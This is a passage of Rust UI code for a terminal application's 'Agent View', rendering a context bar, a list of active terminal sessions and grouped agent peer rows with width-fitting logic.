    }
    theme.colors.linha
}

fn render_context_bar(
    theme: &TermothTheme,
    model: &AgentViewModel,
    content_width: f32,
    actions: &AgentViewActions,
) -> Div {
    let (heading_font, heading_size, heading_lh) = ui_semibold_font(theme);
    let (cap_font, cap_size, cap_lh) = caption_font(theme);
    let (metric_font, _, _) = mono_metric_font(theme);
    let (summary_font, _, _) = footer_font(theme);

    let compact_bar = content_width.is_finite() && content_width < COMPACT_HEADER_WIDTH_PX;
    let narrow_bar = content_width.is_finite() && content_width < NARROW_LAYOUT_WIDTH_PX;
    let ghost_hover_bg = theme.colors.papel.alpha(0.08);
    let ghost_hover_fg = theme.colors.papel;
    let seg_hover_bg = theme.colors.papel.alpha(0.06);
    let seg_hover_fg = theme.colors.texto;

    let all_active = model.timeline_filter_pane.is_none();
    let pane_filter_active = model.timeline_filter_pane.is_some();

    let on_filter_all = Rc::clone(&actions.on_set_timeline_filter);
    let on_blur_all = Rc::clone(&actions.on_blur_composer);
    let mut all_btn = div()
        .id("agent-view-filter-all")
        .h(px(20.0))
        .px(if narrow_bar { px(6.0) } else { px(8.0) })
        .flex_shrink_0()
        .flex()
        .items_center()
        .justify_center()
        .rounded(px(4.0))
        .font(cap_font.clone())
        .text_size(px(11.0))
        .line_height(px(14.0))
        .cursor_pointer()
        .on_mouse_down(MouseButton::Left, move |_, window, cx| {
            cx.stop_propagation();
            on_blur_all(window, cx);
        })
        .on_click(move |_, window, cx| {
            cx.stop_propagation();
            on_filter_all(None, window, cx);
        })
        .child(if narrow_bar { "All" } else { "All panes" });
    if all_active {
        all_btn = all_btn
            .bg(theme.colors.grafite)
            .text_color(theme.colors.papel);
    } else {
        all_btn = all_btn
            .text_color(theme.colors.apagado)
            .hover(move |s| s.bg(seg_hover_bg).text_color(seg_hover_fg));
    }

    let second_label: SharedString = match model.timeline_filter_label.as_ref() {
        Some(label) => label.clone(),
        None if narrow_bar => SharedString::from("Pane"),
        None => SharedString::from("Focused pane"),
    };
    let mut focused_btn = div()
        .id("agent-view-filter-pane")
        .h(px(20.0))
        .max_w(if narrow_bar { px(72.0) } else { px(128.0) })
        .px(if narrow_bar { px(6.0) } else { px(8.0) })
        .min_w(px(0.0))
        .flex_shrink_1()
        .overflow_hidden()
        .flex()
        .items_center()
        .justify_center()
        .rounded(px(4.0))
        .font(cap_font.clone())
        .text_size(px(11.0))
        .line_height(px(14.0))
        .child(div().min_w(px(0.0)).truncate().child(second_label));

    if pane_filter_active {
        let on_blur_focused = Rc::clone(&actions.on_blur_composer);
        focused_btn = focused_btn
            .bg(theme.colors.grafite)
            .text_color(theme.colors.papel)
            .on_mouse_down(MouseButton::Left, move |_, window, cx| {
                cx.stop_propagation();
                on_blur_focused(window, cx);
            });
    } else if let Some(target_pid) = model.focused_pane_id {
        let on_filter_focused = Rc::clone(&actions.on_set_timeline_filter);
        let on_blur_focused = Rc::clone(&actions.on_blur_composer);
        focused_btn = focused_btn
            .text_color(theme.colors.apagado)
            .cursor_pointer()
            .hover(move |s| s.bg(seg_hover_bg).text_color(seg_hover_fg))
            .on_mouse_down(MouseButton::Left, move |_, window, cx| {
                cx.stop_propagation();
                on_blur_focused(window, cx);
            })
            .on_click(move |_, window, cx| {
                cx.stop_propagation();
                on_filter_focused(Some(target_pid), window, cx);
            });
    } else {
        focused_btn = focused_btn.text_color(theme.colors.apagado.alpha(0.45));
    }

    let filter_pill = div()
        .h(px(24.0))
        .p(px(2.0))
        .min_w(px(0.0))
        .flex_shrink_1()
        .overflow_hidden()
        .flex()
        .flex_row()
        .items_center()
        .gap(px(2.0))
        .rounded(px(6.0))
        .bg(srgb(0x14, 0x15, 0x17))
        .border_1()
        .border_color(chrome_hairline(theme))
        .child(all_btn)
        .child(focused_btn);

    let mut left_cluster = div()
        .flex_1()
        .flex_shrink_1()
        .min_w(px(0.0))
        .flex()
        .flex_row()
        .items_center()
        .gap(if narrow_bar { px(6.0) } else { px(10.0) })
        .overflow_hidden()
        .children(
            (!content_width.is_finite() || content_width >= TITLELESS_BAR_WIDTH_PX).then(|| {
                div()
                    .flex_shrink_0()
                    .font(heading_font)
                    .text_size(heading_size)
                    .line_height(heading_lh)
                    .text_color(theme.colors.papel)
                    .child("Agent View")
            }),
        );

    let asks_for_you = model
        .total_pending_asks
        .saturating_sub(model.agent_questions_count);
    if !compact_bar {
        let mut summary = format!(
            "{} {} · {} mthop · {} {}",
            model.total_panes,
            plural_noun(model.total_panes, "session", "sessions"),
            model.total_peers,
            asks_for_you,
            plural_noun(asks_for_you, "ask", "asks"),
        );
        if model.agent_questions_count > 0 {
            summary.push_str(&format!(
                " · {} between agents",
                model.agent_questions_count
            ));
        }
        left_cluster = left_cluster.child(
            div()
                .flex_shrink_1()
                .min_w(px(0.0))
                .truncate()
                .font(summary_font)
                .text_size(px(11.5))
                .line_height(px(15.0))
                .text_color(theme.colors.apagado)
                .child(SharedString::from(summary)),
        );
    }

    left_cluster = left_cluster.child(filter_pill);

    let on_refresh = Rc::clone(&actions.on_refresh);
    let on_blur_refresh = Rc::clone(&actions.on_blur_composer);
    let mut refresh_btn = div()
        .id("agent-view-refresh")
        .h(px(24.0))
        .px(px(7.0))
        .flex_shrink_0()
        .flex()
        .flex_row()
        .items_center()
        .gap(px(5.0))
        .rounded(px(5.0))
        .bg(theme.colors.noite)
        .border_1()
        .border_color(chrome_hairline(theme))
        .font(cap_font.clone())
        .text_size(cap_size)
        .line_height(cap_lh)
        .text_color(theme.colors.apagado)
        .cursor_pointer()
        .hover(move |s| s.bg(ghost_hover_bg).text_color(ghost_hover_fg))
        .on_mouse_down(MouseButton::Left, move |_, window, cx| {
            cx.stop_propagation();
            on_blur_refresh(window, cx);
        })
        .on_click(move |_, window, cx| {
            cx.stop_propagation();
            on_refresh(window, cx);
        })
        .child(
            div()
                .font(mono_font(FontWeight::NORMAL))
                .text_size(px(10.0))
                .child("\u{f021}"),
        );
    if !compact_bar {
        refresh_btn = refresh_btn.child("Refresh");
    }

    let (asks_bg, asks_border, asks_fg, asks_hover_bg) = if asks_for_you > 0 {
        let accent = match model.highest_ask_priority {
            Some(PendingAskPriority::P0Critical) => theme.colors.erro,
            _ => theme.colors.cursor,
        };
        (
            accent.alpha(0.16),
            accent.alpha(0.42),
            theme.colors.papel,
            accent.alpha(0.24),
        )
    } else {
        (
            theme.colors.noite,
            chrome_hairline(theme),
            theme.colors.texto,
            ghost_hover_bg,
        )
    };
    let asks_label = if compact_bar {
        if asks_for_you > 0 {
            SharedString::from(format!("Asks ({asks_for_you})"))
        } else {
            SharedString::from("Asks")
        }
    } else if asks_for_you > 0 {
        SharedString::from(format!(
            "Asks Hub · {} ({})",
            asks_for_you,
            format_primary_shortcut("J")
        ))
    } else {
        SharedString::from(format!("Asks Hub ({})", format_primary_shortcut("J")))
    };
    let on_open_asks = Rc::clone(&actions.on_open_asks_hub);
    let on_blur_asks = Rc::clone(&actions.on_blur_composer);
    let asks_btn = div()
        .id("agent-view-open-asks")
        .h(px(24.0))
        .px(px(8.0))
        .flex_shrink_0()
        .flex()
        .items_center()
        .justify_center()
        .rounded(px(5.0))
        .bg(asks_bg)
        .border_1()
        .border_color(asks_border)
        .font(metric_font)
        .text_size(px(11.0))
        .line_height(px(14.0))
        .text_color(asks_fg)
        .cursor_pointer()
        .hover(move |s| s.bg(asks_hover_bg).text_color(ghost_hover_fg))
        .on_mouse_down(MouseButton::Left, move |_, window, cx| {
            cx.stop_propagation();
            on_blur_asks(window, cx);
        })
        .on_click(move |_, window, cx| {
            cx.stop_propagation();
            on_open_asks(window, cx);
        })
        .child(asks_label);

    let quota_label = match (model.quota_low, compact_bar) {
        (0, _) => SharedString::from("Quota"),
        (_, true) => SharedString::from("Quota · low"),
        (low, false) => SharedString::from(format!("Quota · {low} low")),
    };
    let on_open_quota = Rc::clone(&actions.on_open_quota);
    let on_blur_quota = Rc::clone(&actions.on_blur_composer);
    let mut quota_btn = div()
        .id("agent-view-open-quota")
        .h(px(24.0))
        .px(px(8.0))
        .flex_shrink_0()
        .flex()
        .items_center()
        .justify_center()
        .rounded(px(5.0))
        .bg(theme.colors.noite)
        .border_1()
        .border_color(if model.quota_low > 0 {
            theme.colors.cursor.alpha(0.42)
        } else {
            chrome_hairline(theme)
        })
        .font(cap_font.clone())
        .text_size(cap_size)
        .line_height(cap_lh)
        .text_color(theme.colors.texto)
        .cursor_pointer()
        .hover(move |s| s.bg(ghost_hover_bg).text_color(ghost_hover_fg))
        .on_mouse_down(MouseButton::Left, move |_, window, cx| {
            cx.stop_propagation();
            on_blur_quota(window, cx);
        })
        .on_click(move |_, window, cx| {
            cx.stop_propagation();
            on_open_quota(window, cx);
        })
        .child(quota_label);
    if !model.dialog_open {
        let shortcut = format_secondary_shift_shortcut("L");
        quota_btn = quota_btn.tooltip(text_tooltip(
            theme,
            vec![SharedString::from(format!("Account quota ({shortcut})"))],
        ));
    }

    let return_label = if compact_bar {
        SharedString::from("Terminal")
    } else {
        SharedString::from(format!(
            "Terminal ({})",
            format_secondary_shift_shortcut("V")
        ))
    };
    let on_return = Rc::clone(&actions.on_return_to_terminal);
    let on_blur_return = Rc::clone(&actions.on_blur_composer);
    let return_btn = div()
        .id("agent-view-back-terminal")
        .h(px(24.0))
        .px(px(8.0))
        .flex_shrink_0()
        .flex()
        .items_center()
        .justify_center()
        .rounded(px(5.0))
        .bg(theme.colors.noite)
        .border_1()
        .border_color(overlay_hairline(theme))
        .font(cap_font)
        .text_size(cap_size)
        .line_height(cap_lh)
        .text_color(theme.colors.texto)
        .cursor_pointer()
        .hover(move |s| s.bg(ghost_hover_bg).text_color(ghost_hover_fg))
        .on_mouse_down(MouseButton::Left, move |_, window, cx| {
            cx.stop_propagation();
            on_blur_return(window, cx);
        })
        .on_click(move |_, window, cx| {
            cx.stop_propagation();
            on_return(window, cx);
        })
        .child(return_label);

    div()
        .w_full()
        .h(px(40.0))
        .px(px(12.0))
        .flex_shrink_0()
        .flex()
        .flex_row()
        .items_center()
        .justify_between()
        .gap(px(8.0))
        .bg(theme.colors.carvao)
        .border_b_1()
        .border_color(chrome_hairline(theme))
        .child(left_cluster)
        .child(
            div()
                .flex_shrink_0()
                .flex()
                .flex_row()
                .items_center()
                .gap(px(6.0))
                .child(refresh_btn)
                .child(quota_btn)
                .child(asks_btn)
                .child(return_btn),
        )
}

fn render_roster_sections(
    theme: &TermothTheme,
    model: &AgentViewModel,
    roster_width: f32,
    text_system: &WindowTextSystem,
    scroll: &ScrollHandle,
    actions: &AgentViewActions,
) -> (Div, Div) {
    let (label_font, _, _) = ui_label_font(theme);
    let (cap_font, cap_size, cap_lh) = caption_font(theme);
    let (metric_font, _, _) = mono_metric_font(theme);

    let row_hover_bg = srgb(0x23, 0x25, 0x28);
    let ghost_hover_bg = theme.colors.papel.alpha(0.10);
    let ghost_hover_fg = theme.colors.papel;

    // Section 1: Active Sessions.
    let mut sessions_section = div()
        .w_full()
        .flex_shrink_0()
        .flex()
        .flex_col()
        .gap(px(5.0))
        .child(
            div()
                .w_full()
                .flex()
                .flex_row()
                .items_center()
                .justify_between()
                .gap(px(6.0))
                .child(
                    div()
                        .font(cap_font.clone())
                        .text_size(px(10.5))
                        .line_height(px(14.0))
                        .text_color(theme.colors.apagado)
                        .child("ACTIVE SESSIONS"),
                )
                .child(
                    div()
                        .font(metric_font.clone())
                        .text_size(px(10.5))
                        .line_height(px(14.0))
                        .text_color(theme.colors.apagado)
                        .child(SharedString::from(model.sessions.len().to_string())),
                ),
        );

    if model.sessions.is_empty() {
        sessions_section = sessions_section.child(
            div()
                .w_full()
                .flex_shrink_0()
                .px(px(8.0))
                .py(px(8.0))
                .rounded(px(6.0))
                .bg(theme.colors.noite)
                .border_1()
                .border_color(chrome_hairline(theme))
                .font(cap_font.clone())
                .text_size(cap_size)
                .line_height(cap_lh)
                .text_color(theme.colors.apagado)
                .child("No active terminal sessions"),
        );
    } else {
        for session in &model.sessions {
            let pane_id = session.pane_id;
            let on_toggle_filter = Rc::clone(&actions.on_toggle_pane_filter);
            let on_jump = Rc::clone(&actions.on_jump_to_pane);
            let on_blur_row = Rc::clone(&actions.on_blur_composer);
            let on_blur_open = Rc::clone(&actions.on_blur_composer);
            let row_bg = if session.is_timeline_filtered {
                theme.colors.grafite
            } else {
                theme.colors.noite
            };

            let (cap_chip_label, cap_chip_bg, cap_chip_border, cap_chip_fg) =
                if session.has_hook_capability {
                    (
                        "hook",
                        theme.colors.asa.alpha(0.16),
                        theme.colors.asa.alpha(0.40),
                        theme.colors.luz,
                    )
                } else {
                    (
                        "terminal",
                        theme.colors.carvao,
                        chrome_hairline(theme),
                        theme.colors.apagado,
                    )
                };

            let mut meta_line = div()
                .w_full()
                .flex()
                .flex_row()
                .items_center()
                .gap(px(5.0))
                .overflow_hidden()
                .child(
                    div()
                        .flex_shrink_0()
                        .px(px(4.0))
                        .py(px(0.5))
                        .rounded(theme.geometry.radius_compact)
                        .bg(cap_chip_bg)
                        .border_1()
                        .border_color(cap_chip_border)
                        .font(metric_font.clone())
                        .text_size(px(9.5))
                        .line_height(px(12.0))
                        .text_color(cap_chip_fg)
                        .child(cap_chip_label),
                );

            if !session.cwd_basename.is_empty() {
                meta_line = meta_line.child(
                    div()
                        .flex_1()
                        .min_w(px(0.0))
                        .truncate()
                        .font(cap_font.clone())
                        .text_size(px(10.5))
                        .line_height(px(14.0))
                        .text_color(theme.colors.apagado)
                        .child(session.cwd_basename.clone()),
                );
            }

            let mut row = div()
                .id(SharedString::from(format!(
                    "agent-view-session-{}",
                    pane_id.0
                )))
                .w_full()
                .flex_shrink_0()
                .px(px(8.0))
                .py(px(6.0))
                .flex()
                .flex_row()
                .items_center()
                .justify_between()
                .gap(px(6.0))
                .rounded(px(7.0))
                .bg(row_bg)
                .border_1()
                .border_color(if session.is_timeline_filtered {
                    theme.colors.asa.alpha(0.60)
                } else {
                    chrome_hairline(theme)
                })
                .cursor_pointer()
                .on_mouse_down(MouseButton::Left, move |_, window, cx| {
                    cx.stop_propagation();
                    on_blur_row(window, cx);
                })
                .on_click(move |_, window, cx| {
                    cx.stop_propagation();
                    on_toggle_filter(pane_id, window, cx);
                })
                .child(
                    div()
                        .flex_1()
                        .min_w(px(0.0))
                        .flex()
                        .flex_row()
                        .items_center()
                        .gap(px(8.0))
                        .overflow_hidden()
                        .child(session_badge_with_status(
                            theme,
                            session.badge,
                            session.cursor_state,
                            row_bg,
                            22.0,
                        ))
                        .child(
                            div()
                                .flex_1()
                                .min_w(px(0.0))
                                .flex()
                                .flex_col()
                                .gap(px(2.0))
                                .overflow_hidden()
                                .child(
                                    div()
                                        .w_full()
                                        .truncate()
                                        .font(label_font.clone())
                                        .text_size(px(12.5))
                                        .line_height(px(16.0))
                                        .text_color(
                                            if session.is_timeline_filtered
                                                || session.is_active_pane
                                            {
                                                theme.colors.papel
                                            } else {
                                                theme.colors.texto
                                            },
                                        )
                                        .child(session.title.clone()),
                                )
                                .child(meta_line),
                        ),
                )
                .child(
                    // Fixed-width `Open ↵` control reserves exact width at all times (zero CLS).
                    div()
                        .id(SharedString::from(format!(
                            "agent-view-session-open-{}",
                            pane_id.0
                        )))
                        .w(px(48.0))
                        .h(px(22.0))
                        .flex_shrink_0()
                        .flex()
                        .items_center()
                        .justify_center()
                        .rounded(px(4.0))
                        .bg(theme.colors.carvao)
                        .border_1()
                        .border_color(overlay_hairline(theme))
                        .font(cap_font.clone())
                        .text_size(px(10.5))
                        .line_height(px(13.0))
                        .text_color(theme.colors.texto)
                        .cursor_pointer()
                        .hover(move |s| s.bg(ghost_hover_bg).text_color(ghost_hover_fg))
                        .on_mouse_down(MouseButton::Left, move |_, window, cx| {
                            cx.stop_propagation();
                            on_blur_open(window, cx);
                        })
                        .on_click(move |_, window, cx| {
                            cx.stop_propagation();
                            on_jump(pane_id, window, cx);
                        })
                        .child("Open ↵"),
                );

            if !session.is_timeline_filtered {
                row = row.hover(move |s| s.bg(row_hover_bg));
            }
            sessions_section = sessions_section.child(row);
        }
    }

    // Section 2: `mthop` Peers (read-only).
    let mut peers_section = div()
        .w_full()
        .flex_shrink_0()
        .flex()
        .flex_col()
        .gap(px(5.0))
        .child(
            div()
                .w_full()
                .h(px(15.0))
                .flex()
                .flex_row()
                .items_center()
                .justify_between()
                .gap(px(6.0))
                .child(
                    div()
                        // Shrinks, so a long notice is cut and the count stays.
                        .flex_1()
                        .min_w(px(0.0))
                        .overflow_hidden()
                        .flex()
                        .flex_row()
                        .items_center()
                        .gap(px(5.0))
                        .child(
                            div()
                                .flex_shrink_0()
                                .font(cap_font.clone())
                                .text_size(px(10.5))
                                .line_height(px(14.0))
                                .text_color(theme.colors.apagado)
                                .child("MTHOP PEERS"),
                        )
                        // In the header's own height, so no row moves.
                        .children(model.peer_notice.clone().map(|notice| {
                            let mut said = div()
                                .id("agent-view-peer-notice")
                                .flex_1()
                                .min_w(px(0.0))
                                .truncate()
                                .font(cap_font.clone())
                                .text_size(px(10.5))
                                .line_height(px(14.0))
                                .text_color(theme.colors.texto)
                                .child(notice.clone());
                            // The header keeps its height: a cut notice is read whole here.
                            if !model.dialog_open {
                                said = said.tooltip(text_tooltip(theme, vec![notice]));
                            }
                            said
                        }))
                        .children(
                            model
                                .peer_notice
                                .is_none()
                                .then(|| render_peer_confirmation(theme, model))
                                .flatten(),
                        ),
                )
                .child(
                    div()
                        .flex_shrink_0()
                        .font(metric_font.clone())
                        .text_size(px(10.5))
                        .line_height(px(14.0))
                        .text_color(theme.colors.apagado)
                        .child(SharedString::from(model.peers.len().to_string())),
                ),
        );

    if let Some(report) = model
        .peer_report
        .as_ref()
        .filter(|report| !report.leaves_by_itself())
    {
        peers_section = peers_section.child(render_peer_report(theme, model, report, actions));
    }
    peers_section = peers_section.relative().child(model.peer_list_area.probe());

    if model.peers.is_empty() {
        peers_section = peers_section.child(
            div()
                .w_full()
                .flex_shrink_0()
                .px(px(8.0))
                .py(px(8.0))
                .rounded(px(6.0))
                .bg(theme.colors.noite)
                .border_1()
                .border_color(chrome_hairline(theme))
                .font(cap_font)
                .text_size(cap_size)
                .line_height(cap_lh)
                .text_color(theme.colors.apagado)
                .flex()
                .flex_col()
                .gap(px(6.0))
                .child(mthop_empty_text(model.mthop_bus))
                .children(
                    (model.mthop_bus == Some(MthopBusState::NotFound))
                        .then(|| render_mthop_install(theme, model.mthop_cmd_copied, actions)),
                ),
        );
    } else {
        peers_section = render_peer_groups(
            theme,
            model,
            roster_width,
            text_system,
            scroll,
            peers_section,
            actions,
        );
    }

    (sessions_section, peers_section)
}

fn render_peer_groups(
    theme: &TermothTheme,
    model: &AgentViewModel,
    roster_width: f32,
    text_system: &WindowTextSystem,
    scroll: &ScrollHandle,
    mut section: Div,
    actions: &AgentViewActions,
) -> Div {
    let (cap_font, cap_size, cap_lh) = caption_font(theme);
    let filterable = model.peers.len() > PEER_FILTER_MIN_PEERS;
    let filter = effective_peer_filter(model.peers.len(), &model.peer_filter);
    if filterable {
        let on_focus = Rc::clone(&actions.on_focus_peer_filter);
        section = section.child(
            render_query_box(theme, filter, "Filter sessions…", model.peer_filter_focused)
                .w_full()
                .flex_shrink_0()
                .cursor_text()
                .on_mouse_down(MouseButton::Left, move |_, window, cx| {
                    cx.stop_propagation();
                    on_focus(window, cx);
                }),
        );
    }

    let groups = group_peers(&model.peers, filter);
    let heading = |text: String| {
        div()
            .w_full()
            .flex_shrink_0()
            .pt(px(4.0))
            .font(cap_font.clone())
            .text_size(px(10.5))
            .line_height(px(14.0))
            .text_color(theme.colors.apagado)
            .child(SharedString::from(text))
    };

    for (label, peers) in [
        ("NEEDS ATTENTION", &groups.attention),
        ("RUNNING", &groups.running),
    ] {
        if peers.is_empty() {
            continue;
        }
        section = section.child(heading(format!("{label} · {}", peers.len())));
        for (index, peer) in peers.iter().enumerate() {
            let row = render_peer_row(
                theme,
                (label, index),
                peer,
                model,
                roster_width,
                text_system,
                actions,
            );
            section = section.child(probed(row, peer, model, scroll));
        }
    }

    if !groups.offline.is_empty() {
        let searching = !filter.trim().is_empty();
        let expanded = offline_group_shown(model.offline_expanded, filter);
        let chevron = if expanded { "▾" } else { "▸" };
        let mut label = format!("{chevron} OFFLINE · {}", groups.offline.len());
        let pending = groups
            .offline
            .iter()
            .filter(|peer| peer.has_pending())
            .count();
        if !expanded && pending > 0 {
            label.push_str(&format!(" · {pending} pending"));
        }
        let mut header = heading(label).id("agent-view-offline-peers");
        if !searching {
            let on_toggle = Rc::clone(&actions.on_toggle_offline_peers);
            let on_blur = Rc::clone(&actions.on_blur_composer);
            let hover_fg = theme.colors.papel;
            header = header
                .cursor_pointer()
                .hover(move |s| s.text_color(hover_fg))
                .on_mouse_down(MouseButton::Left, move |_, window, cx| {
                    cx.stop_propagation();
                    on_blur(window, cx);
                })
                .on_click(move |_, window, cx| {
                    cx.stop_propagation();
                    on_toggle(window, cx);
                });
        }
        section = section.child(header);
        if expanded {
            let closed = forgettable_shown_keys(&groups, expanded);
            if model.can_forget && !closed.is_empty() {
                // Not the session being opened.
                let opening = model.resuming;
                let matching = groups
                    .offline
                    .iter()
                    .filter(|peer| {
                        peer.forgettable
                            && opening != Some(peer.key)
                            && model.forget_age.takes(peer.last_used_at_ms, model.now_ms)
                    })
                    .count();
                let label = model.forget_age.button_label(matching);
                let closed: Vec<u64> = closed
                    .into_iter()
                    .filter(|key| opening != Some(*key))
                    .collect();
                let enabled = model.forgetting.is_none() && !closed.is_empty();
                section =
                    section.child(div().flex().flex_row().justify_end().child(forget_button(
                        theme,
                        "agent-view-forget-all".into(),
                        label.into(),
                        enabled.then_some(closed),
                        &actions.on_ask_forget_closed,
                        actions,
                    )));
            }
            for (index, peer) in groups.offline.iter().enumerate() {
                let row = render_peer_row(
                    theme,
                    ("OFFLINE", index),
                    peer,
                    model,
                    roster_width,
                    text_system,
                    actions,
                );
                section = section.child(probed(row, peer, model, scroll));
            }
        }
    }

    if groups.attention.is_empty() && groups.running.is_empty() && groups.offline.is_empty() {
        section = section.child(
            div()
                .font(cap_font.clone())
                .text_size(cap_size)
                .line_height(cap_lh)
                .text_color(theme.colors.apagado)
                .child("No session matches"),
        );
    }
    section
}

/// The selected row also notes where it is, so that the arrow keys can keep it in view.
fn probed(
    row: Stateful<Div>,
    peer: &AgentPeerItem,
    model: &AgentViewModel,
    scroll: &ScrollHandle,
) -> Stateful<Div> {
    let selected = model.peer_cursor == Some(peer.key) && peer.link != PeerLink::Unknown;
    row.children(selected.then(|| model.cursor_view.probe(scroll)))
}

/// What a peer row drops, in this order, so the name keeps its minimum width.
#[derive(Clone, Copy)]
struct PeerRowFit {
    age: bool,
    compact_badge: bool,
    status_word: bool,
}

/// Row items other than the name, each measured with the gap before it.
#[derive(Clone, Copy)]
struct PeerRowWidths {
    name: f32,
    word: f32,
    badge: f32,
    compact_badge: f32,
}

/// The age column and the gap before it.
const PEER_AGE_WIDTH_PX: f32 = 30.0;

fn fit_peer_row(room: f32, widths: PeerRowWidths) -> PeerRowFit {
    let name = widths.name.min(PEER_NAME_MIN_WIDTH_PX);
    let age = name + widths.badge + widths.word + PEER_AGE_WIDTH_PX <= room;
    let compact_badge = !age && name + widths.badge + widths.word > room;
    let badge = if compact_badge {
        widths.compact_badge
    } else {
        widths.badge
    };
    PeerRowFit {
        age,
        compact_badge,
        status_word: age || name + badge + widths.word <= room,
    }
}

/// One line: status dot, name, optional role tag and badge, status word and last use. The name
/// has priority for the width: the tag and the unread count only show when they fit, and in a
/// narrow roster the age, the badge text and the status word give way. The tooltip has them all.
fn render_peer_row(
    theme: &TermothTheme,
    position: (&'static str, usize),
    peer: &AgentPeerItem,
    model: &AgentViewModel,
    roster_width: f32,
    text_system: &WindowTextSystem,
    actions: &AgentViewActions,
) -> Stateful<Div> {
    let now_ms = model.now_ms;
    let (label_font, _, _) = ui_label_font(theme);
    let (metric_font, _, _) = mono_metric_font(theme);
    let word = peer_status_label(peer.status);
    let age = format_age(now_ms, peer.last_used_at_ms);
    // Real widths in the fonts the row draws with; GPUI caches the shaped lines.
    let text_width = |text: &SharedString, font: &Font, size: f32| {
        let run = TextRun {
            len: text.len(),
            font: font.clone(),
            color: theme.colors.texto,
            background_color: None,
            underline: None,
            strikethrough: None,
        };
        let line = text_system.shape_line(text.clone(), px(size), &[run], None);
        f32::from(line.width).ceil()
    };
    // Chip padding, border and the gap before it.
    let chip_width =
        |text: &str| text_width(&SharedString::from(text.to_owned()), &metric_font, 9.5) + 16.0;

    let unanswerable = peer.unanswerable_label();
    // `(full, compact)` text of the pending badge.
    let pending_badge = if peer.needs_reply_count > 0 {
        let count = peer.needs_reply_count;
        Some((format!("{count} reply"), format!("↩{count}")))
    } else if peer.awaiting_reply_count > 0 && unanswerable.is_none() {
        let count = peer.awaiting_reply_count;
        Some((format!("{count} asked"), format!("?{count}")))
    } else {
        None
    };
    let widths = PeerRowWidths {
        name: text_width(&peer.name, &label_font, 12.0),
        word: text_width(&SharedString::from(word), &metric_font, 10.0) + 6.0,
        badge: pending_badge
            .as_ref()
            .map_or(0.0, |(full, _)| chip_width(full)),
        compact_badge: pending_badge
            .as_ref()
            .map_or(0.0, |(_, compact)| chip_width(compact)),
    };
    // Column and row padding, borders, the dot and its gap.
    let room = roster_width - 55.0;
    let fit = fit_peer_row(room, widths);

    let mut details: Vec<TooltipLine> = vec![peer.name.clone().into()];
    details.extend(peer.agent.clone().map(TooltipLine::from));
    for (count, what) in [
        (peer.needs_reply_count, "to reply"),
        (peer.pending_messages, "unread"),
    ] {
        if count > 0 {
            details.push(SharedString::from(format!("{count} {what}")).into());
        }
    }
    if let Some(label) = &unanswerable {
        details.push(SharedString::from(label.clone()).into());
    } else if peer.awaiting_reply_count > 0 {
        let count = peer.awaiting_reply_count;
        details.push(SharedString::from(format!("{count} asked, waiting")).into());
    }
    details.extend(peer.question_lines(now_ms));
    details.push(
        SharedString::from(match age.as_deref() {
            Some("now") => format!("{word} · used just now"),
            Some(age) => format!("{word} · used {age} ago"),
            None => word.to_owned(),
        })
        .into(),
    );

    // Gold only for what the person can act on.
    let badge = pending_badge.map(|(full, compact)| {
        let text = if fit.compact_badge { compact } else { full };
        (text, peer.needs_attention())
    });
    // What the full name and the items kept by `fit` leave for the tag and the unread count.
    let mut left = room - widths.name;
    left -= if fit.compact_badge {
        widths.compact_badge
    } else {
        widths.badge
    };
    if fit.status_word {
        left -= widths.word;
    }
    if fit.age {
        left -= PEER_AGE_WIDTH_PX;
    }
    let mut fits = |width: f32| {
        let fits = width <= left;
        if fits {
            left -= width;
        }
        fits
    };
    let tag = peer.agent.as_ref().filter(|tag| {
        let tag_lower = tag.trim().to_lowercase();
        !tag_lower.is_empty()
            && !peer.name.to_lowercase().starts_with(&tag_lower)
            && fits(chip_width(tag))
    });
    let badge = badge.or_else(|| {
        let text = format!("{} unread", peer.pending_messages);
        (peer.pending_messages > 0 && fits(chip_width(&text))).then_some((text, false))
    });

    let chip = |text: SharedString, bg: Hsla, border: Hsla, fg: Hsla| {
        badge_chip(theme, text, bg, border, fg)
            .px(px(4.0))
            .py(px(0.5))
            .text_size(px(9.5))
            .line_height(px(12.0))
    };
    let meta = |text: SharedString| {
        div()
            .flex_shrink_0()
            .font(metric_font.clone())
            .text_size(px(10.0))
            .line_height(px(13.0))
            .text_color(theme.colors.apagado)
            .child(text)
    };

    let name_keep = widths.name.min(PEER_NAME_MIN_WIDTH_PX);

    let line = div()
        .w_full()
        .flex()
        .flex_row()
        .items_center()
        .gap(px(6.0))
        .overflow_hidden()
        .child(
            div()
                .w(px(7.0))
                .h(px(7.0))
                .flex_shrink_0()
                .rounded(theme.geometry.radius_pill)
                .bg(peer_status_dot_color(theme, peer.status)),
        )
        .child(
            div()
                .flex_1()
                .min_w(px(name_keep))
                .truncate()
                .font(label_font)
                .text_size(px(12.0))
                .line_height(px(16.0))
                .text_color(if peer.is_open() {
                    theme.colors.papel
                } else {
                    theme.colors.texto
                })
                .child(peer.name.clone()),
        )
        .children(tag.map(|tag| {
            chip(
                tag.clone(),
                theme.colors.carvao,
                chrome_hairline(theme),
                theme.colors.apagado,
            )
        }))
        .children(badge.map(|(text, gold)| {
            let (bg, border, fg) = if gold {
                (
                    theme.colors.cursor.alpha(0.16),
                    theme.colors.cursor.alpha(0.42),
                    theme.colors.cursor,
                )
            } else {
                (
                    theme.colors.carvao,
                    chrome_hairline(theme),
                    theme.colors.apagado,
                )
            };
            chip(SharedString::from(text), bg, border, fg)
        }))
        .children(fit.status_word.then(|| meta(SharedString::from(word))))
        .children(fit.age.then(|| {
            meta(SharedString::from(age.unwrap_or_default()))
                .w(px(24.0))
                .flex()
                .justify_end()
        }));

    let selected = model.peer_cursor == Some(peer.key) && peer.link != PeerLink::Unknown;
    let mut row = div()
        // By key, not position: a refresh that swaps rows between press and release must not
        // turn the click into another peer's.
        .id(if peer.key == 0 {
            // No key, no click: a daemon this old places no session.
            SharedString::from(format!("agent-view-peer-{}-{}", position.0, position.1))
        } else {
            SharedString::from(format!("agent-view-peer-{}", peer.key))
        })
        .relative()
        .w_full()
        .flex_shrink_0()
        .px(px(8.0))
        .py(px(5.0))
        .flex()
        .flex_col()
        .gap(px(2.0))
        .overflow_hidden()
        .rounded(px(6.0))
        .bg(if selected {
            theme.colors.grafite
        } else {
            theme.colors.noite
        })
        .border_1()
        .border_color(if selected {
            theme.colors.asa.alpha(0.60)
        } else {
            chrome_hairline(theme)
        })
        .child(line)
        .children(unanswerable.map(|label| {
            let (cap_font, _, _) = caption_font(theme);
            div()
                .w_full()
                .pl(px(13.0))
                .truncate()
                .font(cap_font)
                .text_size(px(10.5))
                .line_height(px(14.0))
                .text_color(theme.colors.apagado)
                .child(SharedString::from(label))
        }))
